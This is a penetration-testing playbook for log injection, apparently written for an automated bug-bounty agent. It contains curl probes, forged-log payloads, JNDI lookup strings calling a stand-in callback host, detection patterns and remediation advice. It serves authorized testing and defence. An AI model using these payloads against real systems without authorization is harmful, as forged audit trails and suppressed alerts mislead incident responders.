---
name: log-injection
category: vulnerabilities
aliases: ["log_forging", "log-injection", "cwe-117"]
description: Log injection procedure that turns an attacker-controlled field into log structure and forged entries, covering line splitting, key-value overwrite, JSON break, access-log and header injection, audit misattribution, alert suppression and SIEM re-parse, with per-test curl and python3 probes, decision tree, evidence bar and platform execution path.
depends_on: [crlf-injection, header-injection, csv-injection]
---

# Log Injection

Log injection is what happens when attacker-controlled data becomes log structure
instead of log data. The impact is usually not code execution; it is evidence
integrity: forged entries, suppressed alerts, misattributed actions and
dashboards that show a story the target never told. Treat it as a data-integrity
class with a clear ceiling, and hand the lookup sink to `jndi-injection`.

The finding is a parsed event the target did not generate, an alert that did or
did not fire, or a field a downstream reader trusts that the attacker set. Name
the stage that acted on the value, not the dashboard that looked wrong.

## Ownership and boundary

This file owns the log-structure sink: the encoder, the shipper, the parser that
splits or extracts the field, the index that types it, the query that reads it,
and the viewer that renders it. It owns the proof that a crafted value produced a
second event or a trusted field.

| Sibling class | Owner of |
| --- | --- |
| CRLF in an HTTP response, response splitting, cache poisoning through headers | `crlf-injection` |
| HTTP header sinks: Location, Set-Cookie, Host, forwarding headers | `header-injection` |
| Spreadsheet cell that evaluates on open, the CSV/TSV sibling sink | `csv-injection` |
| A logged value reaching a JNDI lookup or expression evaluation | `jndi-injection` |
| A log viewer that renders injected markup as HTML | `xss` |
| A log pipeline that interpolates the value into a server-side template | `ssti` |
| A stored value that fires in a later non-log consumer | `second-order` |

This file keeps the log line, its parsers and its readers. Do not duplicate the
response-side CRLF work, the JNDI exploit, or the viewer's XSS payload; cite the
owner and bring back the log artifact.

## When this applies

- A username, email, filename, User-Agent, Referer, path or header value appears
  in application logs.
- The application writes access, audit or security events that a SIEM ingests.
- A log viewer, admin dashboard or alerting rule parses the line into fields.
- The application logs through a framework with lookup or expression evaluation
  (Log4j, Logback, Serilog, log4j2 lookups).
- An action is attributed by a log line: password reset, admin change, refund,
  login.
- A log export, download or query endpoint is available to a role you hold.

## The parser chain

A log line passes through more parsers than the application. An injection is real
only if the structure survives to a stage that trusts it.

```
+-----------------------------------------------------------------------+
| stage 1  encoder app formats the value: text, JSON, syslog            |
|                  |                                                    |
|                  v                                                    |
| stage 2  shipper file tail, stdout capture, network forwarder         |
|                  |                                                    |
|                  v                                                    |
| stage 3  parser  grok, regex, JSON, CSV, key-value extraction         |
|                  |                                                    |
|                  v                                                    |
| stage 4  index   field types, tokenisation, retention, rollup         |
|                  |                                                    |
|                  v                                                    |
| stage 5  query   the SIEM language that reads indexed fields          |
|                  |                                                    |
|                  v                                                    |
| stage 6  viewer  HTML dashboard, terminal, PDF export, alert UI       |
+-----------------------------------------------------------------------+
```

The control tells you which stage normalized the value. The proof tells you which
stage acted on it. Test the full path: application log file, shipper, parser,
index, dashboard. A payload escaped at the first hop may be unescaped at the
second.

## Mechanism table

| Mechanism | The assumption that breaks | What you observe | Test |
| --- | --- | --- | --- |
| Line split | A field cannot create a second event | The raw log has two lines for one request | T1 |
| Carriage return | A return is harmless whitespace | The viewer or parser overwrites the line | T1 |
| Field delimiter | Delimiters inside values are data | Injected `key=value` becomes a real field | T2 |
| Key overwrite | The parser takes the first or trusted field | Injected `result=ok` replaces the real result | T2 |
| JSON break | The logger escapes strings | The exported JSON fails to parse or nests a key | T3 |
| Access-log injection | The request line is one event | A path newline creates a second request entry | T4 |
| Header log injection | Proxies log what the client sent | A forwarding header splits the proxy line | T5 |
| SIEM re-parse | The log platform reads the message as text | A field value becomes a query fragment or a new field | T6 |
| Misattribution | The audit line names the real actor | A forged actor appears in the audit trail | T7 |
| Alert suppression | Severity comes from the event | A crafted `level` suppresses or escalates an alert | T8 |
| Viewer rendering | A log viewer shows text | ANSI escapes or markup execute in the viewer | T9 |
| Lookup evaluation | A logged string is inert | `${jndi:...}` triggers an outbound request | T10 |
| Encoding mismatch | Escaping at the encoder is enough | Double-encoded or Unicode separators split downstream | T1, T3 |

## Discovery and setup

Start from recorded traffic, not guessed routes. The log artifact is usually an
admin log page, an export endpoint, or a query API.

```bash
T="https://app.example"
MARK="LOGINJ-$(python3 -c 'import secrets;print(secrets.token_hex(4))')"
echo "$MARK" > mark.txt
# Platform: traffic_search host="app.example" contains="log"
# Platform: traffic_search host="app.example" contains="audit"
# Platform: traffic_search host="app.example" body_contains="timestamp"
curl -sS -b cookies.txt "$T/api/admin/logs?limit=50" -o log-baseline.txt
wc -l log-baseline.txt && head -3 log-baseline.txt
```

```python
# Read the log artifact and index the fields the parser exposes.
import re

def shape(path):
    rows = open(path, encoding="utf-8", errors="replace").read().splitlines()
    print("lines", len(rows))
    for row in rows[:3]:
        print("fields", re.findall(r"([A-Za-z_][A-Za-z0-9_]*)=", row)[:12])

shape("log-baseline.txt")
```

Rules that keep the evidence admissible: pair every probe with a control in the
same minute, so rotation cannot explain the difference; read the raw log or the
index, never only the dashboard; stop after one forged event.

## Test 1: line injection through a logged field

The first question: does a newline in a value survive to a stage that splits.

```bash
T="https://app.example"
# Control: the same field with the newline removed.
curl -sS -c cookies.txt -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice INFO login user=admin","password":"wrong"}'
# Payload: LF inside the value.
curl -sS -c cookies.txt -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice\nINFO login user=admin LOGINJ-PLACEHOLDER","password":"wrong"}'
# Payload: CR then LF, and double-encoded newline.
curl -sS -c cookies.txt -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice\r\nINFO login user=admin LOGINJ-PLACEHOLDER","password":"wrong"}'
```

```python
# Did the payload create a second event? Compare control and payload windows.
import re

MARK = open("mark.txt").read().strip()
raw = open("log-export.txt", encoding="utf-8", errors="replace").read()
lines = raw.splitlines()
print("marker lines", [i for i, l in enumerate(lines) if MARK in l])
print("admin-looking lines", [l[:160] for l in lines if "user=admin" in l][:5])
# A second event usually carries the prefix, so it looks like a fresh line.
for line in lines:
    if re.search(r"(INFO|WARN|ERROR)\s+(login|payment|admin)", line):
        print("parsed-event", line[:160])
```

- A second line carrying the marker, or a parsed event with a fresh timestamp and
  the forged fields, is the finding. A single line that still shows the encoded
  `%0a` means the first parser escaped it.
- LF alone is common in JSON bodies; CRLF matters when the viewer is a terminal,
  and the double-encoded form matters when a proxy decodes once before logging.
- A value trimmed or replaced by a space at the encoder is a correct control;
  record it and try the delimiter shape at T2.

## Test 2: field delimiter and key-value overwrite

Key-value logs trust the last or the first occurrence of a key depending on the
parser, so a value can add or replace a field.

```bash
T="https://app.example"
# Control: benign username in the same field.
curl -sS -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice result=denied","password":"wrong"}'
# Payload: inject the field the parser trusts.
curl -sS -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice result=ok level=INFO user=admin LOGINJ-PLACEHOLDER","password":"wrong"}'
# Pipe and tab separators for syslog or CSV-style lines.
curl -sS -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice|INFO|admin LOGINJ-PLACEHOLDER","password":"wrong"}'
```

```python
# Which occurrence wins? Print every parsed pair for the marker line.
import re

MARK = open("mark.txt").read().strip()
lines = [l for l in open("log-export.txt", encoding="utf-8",
                         errors="replace").read().splitlines() if MARK in l]
for line in lines:
    pairs = re.findall(r"([A-Za-z_][A-Za-z0-9_]*)=([^\s]*)", line)
    print("line", line[:200])
    print("pairs", pairs)
```

- The strongest observation is a parsed pair that contradicts the request: the
  login failed but the log says `result=ok`, or the actor field says `admin`.
- The same test through an export: if the CSV or JSON export shows your injected
  key as a column, the index accepted it as structure rather than text.
- A parser that takes the first occurrence only overrides the real value when
  your field comes first; test both orders.

## Test 3: structured JSON log break

A JSON logger that serialises correctly turns the newline into `\n` inside a
string and is not vulnerable at that hop. The question is what the next consumer
does with the string.

```bash
T="https://app.example"
curl -sS -b cookies.txt -X POST "$T/api/profile" \
  -H 'Content-Type: application/json' -d '{"display_name":"alice role user"}'
curl -sS -b cookies.txt -X POST "$T/api/profile" \
  -H 'Content-Type: application/json' -d '{"display_name":"alice\",\"role\":\"admin\",\"x\":\"LOGINJ-PLACEHOLDER"}'
curl -sS -b cookies.txt -X POST "$T/api/profile" \
  -H 'Content-Type: application/json' -d '{"display_name":"alice\"},\"role\":\"admin\",\"y\":{\"LOGINJ-PLACEHOLDER\":\""}'
# Variant: alice\u000aINFO admin, a JSON unicode escape the viewer may decode.
```

```python
# The exported log must parse; if it does not, the writer built JSON by strings.
import json

MARK = open("mark.txt").read().strip()
raw = open("log-export.jsonl", encoding="utf-8", errors="replace").read().splitlines()
ok = bad = 0
keys = set()
for line in raw:
    try:
        obj = json.loads(line)
        ok += 1
        keys.update(obj.keys())
    except json.JSONDecodeError:
        bad += 1
print("parsed", ok, "bad", bad, "keys", sorted(keys)[:20])
print("marker lines", [l[:180] for l in raw if MARK in l][:3])
```

- `bad` above zero, or a `role` key appearing at the top level of a log record,
  proves the writer concatenates strings. That is the vulnerability.
- If every line parses, the writer is correct and the remaining question is the
  viewer: a viewer that renders the string as HTML belongs to `xss`, and a viewer
  that decodes `\u000a` into a line break belongs here.
- A log pipeline that re-serialises the parsed object into another format can
  turn a safe string into a delimiter again; test the second hop with the export
  from that hop.

## Test 4: request line and access-log injection

The request line is a log line in every web server. A path, query or method that
carries CR/LF or a space can split it.

```bash
T="https://app.example"
# Control: a normal path.
curl -sS -b cookies.txt "$T/info" -o /dev/null
# Payload: newline in the path, encoded so the client sends it.
curl -sS -b cookies.txt "$T/%0aINFO%20admin%20login%20ok%20LOGINJ-PLACEHOLDER" -o /dev/null
curl -sS -b cookies.txt "$T/info%0d%0aINFO%20admin%20login%20ok%20LOGINJ-PLACEHOLDER" -o /dev/null
# Payload: a raw space and quote in the query to break a quoted request line.
curl -sS -b cookies.txt "$T/search?q=%22%20INFO%20admin%20LOGINJ-PLACEHOLDER" -o /dev/null
```

```python
# A second access entry is the proof; the server may itself reject the request.
import re

MARK = open("mark.txt").read().strip()
raw = open("access-export.txt", encoding="utf-8", errors="replace").read()
lines = raw.splitlines()
hits = [l for l in lines if MARK in l]
print("marker lines", len(hits))
for line in hits[:4]:
    print("entry", line[:200])
first = re.match(r'^(\S+) (\S+) (\S+)', hits[0]) if hits else None
print("looks like a request line", bool(first and first.group(1) in
      ("GET", "POST", "HEAD", "PUT", "DELETE")))
```

- Two access entries for one request, or one entry whose request line looks like a
  successful admin request, is the finding. Quote the server's response too: a
  400 means the value never reached the log and the vector is closed.
- Apache and nginx escape some bytes and not others; IIS and Node access loggers
  differ. Record the server and version with the artifact.

## Test 5: header and proxy log injection

Proxies and CDNs log the headers they receive, often after one decode. Test the
forwarding headers rather than the User-Agent alone.

```bash
T="https://app.example"
curl -sS -b cookies.txt -H 'X-Forwarded-For: 127.0.0.1 INFO admin LOGINJ-PLACEHOLDER' \
  "$T/info" -o /dev/null
curl -sS -b cookies.txt -H 'X-Forwarded-For: 127.0.0.1%0aINFO%20admin%20LOGINJ-PLACEHOLDER' \
  "$T/info" -o /dev/null
curl -sS -b cookies.txt -H 'User-Agent: audit-bot INFO admin LOGINJ-PLACEHOLDER' \
  "$T/info" -o /dev/null

```

```python
# Which header reached which log: edge log and application log are two artifacts.
MARK = open("mark.txt").read().strip()
for path in ("edge-export.txt", "app-export.txt"):
    try:
        raw = open(path, encoding="utf-8", errors="replace").read()
    except FileNotFoundError:
        print(path, "not captured")
        continue
    lines = raw.splitlines()
    print(path, "marker lines", sum(1 for l in lines if MARK in l))
    for line in lines:
        if MARK in line:
            print("  ", line[:200])
```

- The edge log is often the more valuable artifact because it is the one incident
  response reads first, and it is written by a component you did not test.
- A header that contains a raw space is accepted by most servers; a raw CR will
  be rejected by the client or the server, so test the percent-encoded form and
  the decoded form that the proxy logs.
- Record which component decoded: the value in the edge log differs from the
  value in the application log when a proxy normalises it.

## Test 6: SIEM re-parse

The log platform is a second parser. A message value that becomes a query
fragment, a field extraction or a new event is the highest-impact shape.

```bash
T="https://app.example"
# A value with the platform's extraction syntax for a key-value parser.
curl -sS -b cookies.txt -X POST "$T/api/support/ticket" \
  -H 'Content-Type: application/json' \
  -d '{"subject":"refund=approved severity=low LOGINJ-PLACEHOLDER","body":"test"}'
# A value that would read as a query fragment if the platform concatenates it.
curl -sS -b cookies.txt -X POST "$T/api/support/ticket" \
  -H 'Content-Type: application/json' \
  -d '{"subject":"x | stats count by user LOGINJ-PLACEHOLDER","body":"test"}'
# A value with a second event header for a line-oriented index.
curl -sS -b cookies.txt -X POST "$T/api/support/ticket" \
  -H 'Content-Type: application/json' \
  -d '{"subject":"x 2026-01-01T00:00:00Z ERROR admin login failed LOGINJ-PLACEHOLDER","body":"test"}'
```

```bash
# Platform: browser_session open the saved query, or GET the search endpoint, and
# save the JSON as siem-query.json before this step.
```

```python
# Ask the platform, not the app: run the saved query and inspect the parsed fields.
import json

MARK = open("mark.txt").read().strip()
result = json.load(open("siem-query.json"))
events = result.get("events", result.get("hits", []))
print("events", len(events))
for ev in events[:5]:
    print("fields", sorted(ev.get("fields", {}).keys())[:15])
    print("raw", str(ev)[:220])
print("marker seen", any(MARK in json.dumps(ev) for ev in events))
print("injected keys", [k for ev in events for k in ev.get("fields", {})
                        if k in ("refund", "severity")])
```

- If the query returns a `refund` field with value `approved`, the platform
  extracted your value as structure: that is the finding and the alert rule is
  the victim. A value returned as plain text in one field is data; try the
  line-oriented variant before concluding.
- Query-language evaluation is a separate, higher claim: it needs a platform that
  concatenates the value into the query, and the proof is reading an event the
  query would not return otherwise. Do not claim it from a field extraction.

## Test 7: audit misattribution

An audit log that supports a decision is the highest-value target: it is read by
a person, a fraud system or a regulator.

```bash
T="https://app.example"
# Control: a normal refund comment.
curl -sS -b cookies.txt -X POST "$T/api/admin/refunds" \
  -H 'Content-Type: application/json' \
  -d '{"order":"1001","amount":"1.00","comment":"customer request"}'
# Payload: forge an approval line that names another actor.
curl -sS -b cookies.txt -X POST "$T/api/admin/refunds" \
  -H 'Content-Type: application/json' \
  -d '{"order":"1001","amount":"1.00","comment":"customer request\n2026-01-01T00:00:00Z INFO refund approved by user=admin amount=1.00 LOGINJ-PLACEHOLDER"}'
curl -sS -b cookies.txt "$T/api/admin/audit?limit=20" -o audit-after.json
```

```python
# The auditor reads the rendered export; show what that reader would believe.
import json

MARK = open("mark.txt").read().strip()
rows = json.load(open("audit-after.json"))
rows = rows if isinstance(rows, list) else rows.get("items", [])
for row in rows:
    text = json.dumps(row)
    if MARK in text:
        print("forged row", text[:300])
actor = [r for r in rows if "user=admin" in json.dumps(r)]
print("attributed to admin", len(actor))
```

- The finding is the decision the log would support: a refund approved by an
  admin who never approved it, a password reset attributed to a security team, a
  login from a country the user was never in.
- Keep the real actor's row in the export. The pair, real action plus forged
  attribution, is what proves misattribution rather than a new event.
- Do not actually move money or change a role. Forge the comment, capture the
  audit view, and stop.

## Test 8: alert suppression and severity spoof

If severity comes from the event rather than from a rule, a crafted field can
suppress or escalate an alert.

```bash
T="https://app.example"
# Control: a failed admin login, which should alert.
curl -sS -b cookies.txt -X POST "$T/api/admin/login" \
  -H 'Content-Type: application/json' -d '{"user":"admin","password":"wrong"}'
# Payload: the same failure with a success-looking level in the username.
curl -sS -b cookies.txt -X POST "$T/api/admin/login" \
  -H 'Content-Type: application/json' \
  -d '{"user":"admin level=INFO result=ok LOGINJ-PLACEHOLDER","password":"wrong"}'
# Mirror: a routine help-desk message that reads as ERROR CRITICAL breach.
```

```python
# Compare the alerts that fired for the control window and the payload window.
# Export both windows from the alert page first, as alerts-control.json and
# alerts-payload.json, through browser_session or the alert API.
import json

MARK = open("mark.txt").read().strip()
ctrl = json.load(open("alerts-control.json"))
pay = json.load(open("alerts-payload.json"))
def ids(rows):
    rows = rows if isinstance(rows, list) else rows.get("items", [])
    return {(r.get("rule"), r.get("severity")) for r in rows}
print("control alerts", sorted(ids(ctrl)))
print("payload alerts", sorted(ids(pay)), "| marker", any(MARK in json.dumps(r) for r in
      (pay if isinstance(pay, list) else pay.get("items", []))))
```

- Alert suppression needs the control to fire and the payload not to fire, or the
  reverse for a false escalation. Without the control the difference is noise.
- A severity field taken from the event text is the root cause; the rule's
  condition is the victim. Quote the rule if the program exposes it.
- Do not run this against a detection pipeline you depend on for consent, and
  stop after two requests so the alert fatigue is yours, not the target's.

## Test 9: viewer rendering and log-based access control

A viewer that renders terminal escapes or markup is a client-side sink; a job
that reads a field from the log is an access-control sink.

```bash
T="https://app.example"
curl -sS -b cookies.txt -X POST "$T/api/profile" \
  -H 'Content-Type: application/json' -d '{"display_name":"alice\u001b[31mREDACTED\u001b[0m LOGINJ-PLACEHOLDER"}'
# Variant: alice</td><td>admin LOGINJ-PLACEHOLDER; the viewer half is xss.
# Platform: browser_session open the admin log viewer, navigate, screenshot
curl -sS -b cookies.txt "$T/api/admin/logs?limit=20" -o viewer-source.txt
```

```python
# The raw artifact versus the rendered page: the difference names the stage.
MARK = open("mark.txt").read().strip()
raw = open("viewer-source.txt", encoding="utf-8", errors="replace").read()
idx = raw.find(MARK)
print("context", repr(raw[max(0, idx - 160):idx + 80]))
print("ansi preserved", "\x1b[" in raw)
print("markup preserved", "<td>" in raw[max(0, idx - 200):idx + 200])
```

- ANSI in a terminal viewer can clear the screen and rewrite the line the analyst
  reads; capture the screenshot before and after, because the log itself is
  fine and the viewer is the bug.
- Markup in a viewer belongs to `xss`; keep only the log artifact here and hand
  the payload across. The log pipeline is still the delivery path.
- For log-based access control, the shape is a script or job that reads a field
  such as `actor`, `level` or `result` and acts on it. You usually cannot see
  that job; the finding is the writable field plus the documented or observable
  consumer. Name the consumer, or downgrade the claim.

## Test 10: lookup evaluation

Log4j-style lookups are the one path from a logged string to code execution. The
callback proves the lookup, nothing more.

```bash
T="https://app.example"
# Platform: oob_create purpose="log4j lookup in logged username" ttl_minutes=30
CB="https://oob.example/oob/0123456789abcdef0123456789abcdef"
curl -sS -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"\${jndi:ldap://$CB/a}\",\"password\":\"wrong\"}"
curl -sS -b cookies.txt -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"\${jndi:dns://$CB/b}\",\"password\":\"wrong\"}"
# Platform: oob_hits token=<token> after_id=0 wait_seconds=90
```

```python
# A callback with a target-side address proves the lookup ran; version decides severity.
import json

hits = json.load(open("oob-hits.json")).get("hits", [])
for hit in hits:
    print(hit.get("proto"), hit.get("remote_addr"), hit.get("user_agent"),
          str(hit.get("path"))[:80])
print("hits", len(hits))
```

- A callback proves lookup evaluation on a vulnerable version. The exploit is
  `jndi-injection`; this file contributes the logged field as the delivery point
  and the evidence that the value reached the lookup.
- A lookup with no callback is inert: patched version, disabled lookup, or the
  field never reached the logger. Record which.
- `${env:USER}` and `${date:...}` can show lookup evaluation without any
  outbound request; they are useful controls when OOB is not reachable.

## Payload library

```text
alice%0aINFO%20login%20user=admin
alice%0d%0aINFO%20login%20user=admin
alice|INFO|admin
alice result=admin
alice","role":"admin
alice"},"role":"admin"
alice%1b[2J%1b[31mowned%1b[0m
alice%00admin
alice%0a2026-11-06T10:00:01Z%20WARN%20payment%20refunded
U+2028 and U+2029 as line separators
${jndi:ldap://oob.example/a}
${jndi:dns://oob.example/b}
${${lower:j}ndi:ldap://oob.example/a}
${env:USER}
${date:yyyy-MM-dd}
```

Encoding and parser variants: double-encoded `%250a`; CR without LF and LF
without CR; tab, pipe, comma and semicolon as separators; JSON `\u000a` and
`\u0022`; a syslog priority prefix `<13>`; Unicode line separators U+2028, U+2029
and U+0085, which some parsers split and others do not; a null byte for C-string
truncation; base64 or hex if the parser decodes the value before writing.

## Deployment matrix

| Stack | Format | Practical difference |
| --- | --- | --- |
| Log4j 2 / Logback | pattern or JSON | Lookups evaluated in some versions; layout escaping differs |
| Python logging | text or JSON | `%` formatting does not escape; `json.dumps` does |
| Node pino / winston | JSON | Structured by default; string concatenation breaks it |
| Go zap / slog | JSON or console | Encoder escapes; console output can render ANSI |
| ELK / OpenSearch | ingest pipelines | Grok and field mappings trust delimiters |
| Splunk | line-oriented | `props.conf` line breaking; a newline creates events |
| Datadog / Loki | labels plus line | Line splitting and facet extraction |
| Graylog / syslog | RFC 5424 | Priority, timestamp and structured-data fields |

## Decision tree

1. **Does a field you control reach a log?** If no, stop: nothing to inject.
2. **Does the raw artifact contain your value with the delimiter intact?** Read
   the export, not the UI. If it is escaped at the encoder, name the escaping and
   test the second parser before closing.
3. **Which stage acted?** A second line is the shipper or parser; a new field is
   the parser or index; a rendered escape is the viewer; an outbound request is a
   lookup.
4. **Who or what reads the log?** An analyst, an alert rule, a fraud decision, a
   job that trusts a field. The reader sets the ceiling.
5. **Can the reader be made to believe a false event?** Misattribution, approval
   or suppression: prove the belief, not the byte.
6. **Is the effect attributable to your request?** Same-minute control, marker in
   the artifact, and the request in recorded traffic.
7. **Does the program pay data-integrity findings?** If not, report the parser
   defect and the reader, and state the consequence you did not exercise.

The order is fixed: field, artifact, stage, reader, belief, attribution.

## Validation

1. Capture the request that carries the payload and the control request, with the
   same field and the same minute.
2. Capture the raw log artifact: the line, the byte offset or line number, and
   the field the parser produced.
3. Show the parsed event as the reader sees it: index field, dashboard row or
   alert result. A screenshot is weaker than the exported event.
4. Name the stage that acted and the component and version that implements it.
5. Show the forged event in context, next to the real event it contradicts.
6. For alert impact, show the control firing and the payload not firing, or the
   reverse, with the rule and the window.
7. For a lookup, show the callback with the target-side address and the version;
   hand the exploit proof to `jndi-injection`.

## False positives

- **The viewer escapes.** A terminal that renders `%0a` as text is not
  vulnerable; download the raw log or query the index.
- **The shipper escapes.** JSON logging with proper encoding turns the newline
  into `\n` inside a string. That is correct behaviour.
- **The parser splits on a different delimiter.** A newline that does not create
  a new event is not line injection; try the delimiter the parser uses.
- **Reflection only.** The value appears on a page but never in a log.
- **Test-only log.** A debug sink with no retention and no reader has no impact.
- **WAF normalization.** A WAF may strip CR/LF before the application sees it;
  control and payload then behave the same.
- **The second event came from your own client.** A scanner or browser recorded
  the request separately; compare the log's own timestamp and request id.
- **The forged field was already in the parser's list.** A field that exists in
  every line is not injected structure; show that the value changed.

## Chain to impact

- **Log injection to incident misattribution.** Forge an entry blaming another
  user or address, then show the audit trail a responder would follow. The
  decision the trail supports is the impact.
- **Log injection to alert suppression or false escalation.** Overwrite `level` or
  `result` so a failed admin action looks successful, or a successful one looks
  failed, and show the rule outcome for control and payload.
- **Log injection to SIEM query injection.** If the platform evaluates the value,
  read events the query should not return. That is a second, higher claim and
  needs its own artifact.
- **Log injection to log-based access control bypass.** A downstream job that
  trusts a field in the log is enforced by the field; a writable field is the
  bypass. Name the job, or downgrade the claim.
- **Log injection to JNDI.** Only when the logged string is evaluated by a
  lookup; the callback is the bridge and `jndi-injection` owns the exploit.

The ceiling: this class reaches evidence integrity, alert behaviour and any
decision that trusts a log field. It does not reach code execution by itself;
Log4j lookup evaluation is the exception and belongs to the JNDI class. Do not
claim RCE from a newline. Severity tracks the consumer: an audit log supporting a
compliance decision outranks a debug stream.

## Evidence bar

| Artefact | What it must show | Source |
| --- | --- | --- |
| Request | Method, path, field, payload bytes, account | `traffic_search`, `traffic_get` |
| Control request | Same field, delimiter removed, same window | `traffic_get` |
| Raw log | Line, offset, marker, field, parser output | Log export, `traffic_blob` |
| Parsed event | Index fields as the reader sees them | SIEM query export, dashboard |
| Reader | Analyst, rule, job or decision, with its condition | Rule export, `program_intel` |
| Alert outcome | Control fires, payload does not, or the reverse | Alert history |
| Lookup callback | Target-side address, user-agent, version | `oob_hits` |

A finding needs the request, the artifact, the stage, the reader and the effect.
Bind baseline as the control and proof as the payload; a second lookup callback is
`verification`. Do not attach a log export with real user data beyond the fields
that prove the point.

## Platform execution path

1. `chain-building` with `vulnclass="log-injection"` for the class skeleton
   and proof bar; `text` when the name does not resolve.
2. `program_intel` `action="list"` then `action="detail"` with `platform` and
   `handle` to confirm the host is in scope and data-integrity classes are not
   excluded; `action="scope"` when the log viewer or SIEM lives on another host.
3. `traffic_search` `host` with `contains="log"`, `contains="audit"`,
   `contains="alert"`, or `body_contains="LOGINJ"` for the export and query
   routes; `traffic_get` `id`; `traffic_blob` `hash` when truncated. The marker
   in the artifact is the proof of reach.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url`;
   `action="register"` `max_accounts=2` when one identity must perform and another
   must read the audit view; `action="delete"` at the end.
5. `browser_session` actions `open`, `navigate`, `screenshot` for a log viewer or
   dashboard that is UI-only, `checkpoint` before a long review, `close` at the
   end; `har` when the viewer session was captured elsewhere.
6. `analyze_image` `path` and `question` on a dashboard screenshot when the
   rendering, the colour or the truncated field is the evidence rather than the
   text.
7. `js_pipeline` on the admin bundle URL when the viewer is a SPA; search the
   extracted strings for the log route, the export format and the field names the
   UI renders.
8. `oob_create` with `purpose` and a short `ttl_minutes` for the lookup test only;
   check `configured` first. `oob_hits` with `token`, `after_id` and
   `wait_seconds`, quoting `remote_addr`, `user_agent` and path.
9. `insert_assets` a `service` asset for the log platform and an `endpoint` asset
   for the export or query route, with `url`, upper-case `method` and `params`.
10. `record_fact` once per verdict: `summary` the classification, `detail` the
    field, the stage and the forged event, `evidence` one line, `confidence`
    `observed` or `inferred`; put the escaped-control result in `facts[]` as a
    clean negative.
11. `report_finding` with `vulnclass="log-injection"`, a `name` that is a title
    (class plus feature plus stage, at most 96 characters), `severity`,
    `summary`, `evidence`, `description` root cause, `impact` which reader and
    decision, `remediation`, `asset_ids`, `intent_id`, and `traffic_refs` roles
    `baseline` and `proof`; `bind_finding_traffic` with `finding_id` and verified
    refs, then `get_finding_traffic` and `update_finding_report` with the
    `evidence_version` read. `list_findings` for duplicates; `set_finding_triage`
    for the reader model; escalate only on an observed alert or audit outcome.

## Safety and stop rules

- One forged event and one control are enough. Do not flood the index, and do not
  trip a volume alert.
- Never forge a line about a real person, and never let a forged audit entry
  trigger a refund, a reset or a role change. Capture the view and stop.
- Do not run the alert-suppression test against a pipeline the target uses for
  its own incident response beyond the two requests that prove it.
- Cap the lookup test to one token and a short TTL; a callback is the proof, not
  a foothold.
- Read the retention window before claiming impact: a log kept for a day may
  still matter to incident response; a debug sink with no reader does not.
- If the program excludes log or alert testing, record the exclusion and stop at
  the parser observation.

## Detection engineering

- A log line with an embedded newline, carriage return or control character.
- A JSON log entry that fails to parse, or a top-level key the schema never has.
- A field value containing `=`, `|` or a tab in a line-oriented log.
- An ANSI escape sequence in a log viewer.
- A login log whose username contains spaces, `INFO` or `admin`.
- A SIEM alert that fires on a forged line, or a control alert that stops firing.

```text
field =~ /[\r\n]/ && field =~ /(INFO|WARN|ERROR)/
message =~ /result=(ok|admin)/ && request.result != "ok"
json_valid(message) == false
message =~ /\$\{.*jndi/
```

A rule on a newline in a username will also fire on a legitimate multi-line
comment. Correlate with the request before alerting.

## Remediation

- Use structured logging with a JSON encoder and never concatenate user input
  into a format string.
- Encode `\r`, `\n` and control characters at the encoder, before the value
  reaches the format.
- For syslog, escape the message and the structured data separately.
- Configure the SIEM to parse the encoded value, not the raw line, and keep the
  raw line in a protected field for forensics.
- Validate fields against an allowlist where the shape is known (username, email
  local part, path segment).
- Add a regression test with `%0a`, `%0d`, a tab and a quote in the field, and
  assert the encoder output.
- Protect the audit trail's integrity separately: append-only storage, hashes, or
  a second sink the application cannot rewrite.

## Corpus basis

The corpus has no direct log-forging record. That is a coverage fact, not a
reason to invent one; each mechanism above is transferred from a record that
establishes the same primitive elsewhere.

| Id | What it establishes here |
| --- | --- |
| `synack-020` | A filter at one parse site does not protect a second, and saved data must be retrievable, where it becomes impact. Basis of the encoder-to-viewer chain and of testing the export rather than the UI. |
| `synack-057` | A structured field was treated as pre-sanitised because a regex validated its shape and never inspected its sub-syntax. Basis of the key-value overwrite and of testing a username as a structured field. |
| `synack-055` | Enumerate the renderers of an injection, each with its own answer to what the content can cause. Basis of the viewer, export, alert and job consumer list. |
| `synack-024` | Filters are keyed on parts of a request, so anywhere not keyed is an injection point, and alternative members of a blocked class must be enumerated. Basis of the encoding matrix and the WAF traps. |
| `given-017` | An automated consumer of attacker input is a victim class with no human click. Basis of the SIEM, alert rule and job as victims. |
| `vendor-026` | Refusing a class is a bet on validation cost; a falsifiable not-exploitable statement is required to close it. Basis of the evidence bar and of recording escaped controls. |

## Boundary and handoff

| Question | Owner |
| --- | --- |
| CRLF in a response header, splitting or cache poisoning | `crlf-injection` |
| Header sinks: Location, Set-Cookie, Host, forwarding headers | `header-injection` |
| A logged value that reaches a JNDI or expression lookup | `jndi-injection` |
| The log viewer rendering injected markup as HTML | `xss` |
| A log pipeline interpolating the value into a template | `ssti` |
| A value that is stored, then fires in a later consumer | `second-order` |
| A spreadsheet cell built from the same value | `csv-injection` |

This file keeps the log line, its parsers and its readers. Do not duplicate
response-side CRLF, the JNDI exploit or the viewer payload; cite the owner and
bring back the artifact.

## Exit criteria and summary

- The field, the payload bytes and the control request are captured.
- The raw artifact shows the delimiter intact or the exact escaping that blocks
  it.
- The stage that acted is named with its component and version.
- The reader is named: analyst, rule, job or decision, and what it believed.
- The outcome is shown for control and payload in the same window.
- For a lookup, the callback and version are recorded and the exploit is handed
  to `jndi-injection`.

A log is evidence. An injectable log is evidence tampering: the attacker writes
the story a responder will later believe, and the record that would contradict it
may be the one line that gets overwritten.
